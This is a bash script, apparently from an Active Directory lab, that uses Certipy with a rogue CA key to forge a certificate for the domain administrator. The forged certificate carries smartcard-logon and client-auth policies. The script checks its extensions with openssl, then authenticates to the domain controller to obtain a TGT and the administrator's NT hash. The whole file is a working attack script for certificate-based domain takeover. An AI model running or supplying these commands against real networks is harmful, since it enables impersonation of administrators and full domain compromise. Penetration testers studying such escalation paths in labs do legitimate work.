#!/usr/bin/env bash
set -u
export PATH=$HOME/.local/bin:$PATH
cd /tmp/esc5a || exit 1
DC=10.0.0.10
ts() { date '+%H:%M:%S'; }
echo "[$(ts)] variant A: -application-policies only, no -template"
certipy forge -ca-pfx rogue.pfx -upn 'administrator@lab.local' \
  -sid 'S-1-5-21-1111111111-2222222222-3333333333-500' \
  -application-policies '1.3.6.1.4.1.311.20.2.2' '1.3.6.1.5.5.7.3.2' \
  -crl 'ldap:///' -out fa.pfx 2>&1 | tail -2
openssl pkcs12 -in fa.pfx -passin pass: -clcerts -nokeys 2>/dev/null | openssl x509 -noout -text | grep -E "Extended Key Usage|Smartcard|TLS Web|1\.3\.6\.1" -A2 | head -6
echo "[$(ts)] auth variant A"
certipy auth -pfx fa.pfx -dc-ip $DC -ns $DC 2>&1 | grep -E "Got TGT|Got hash|KDC_ERROR" | head -3
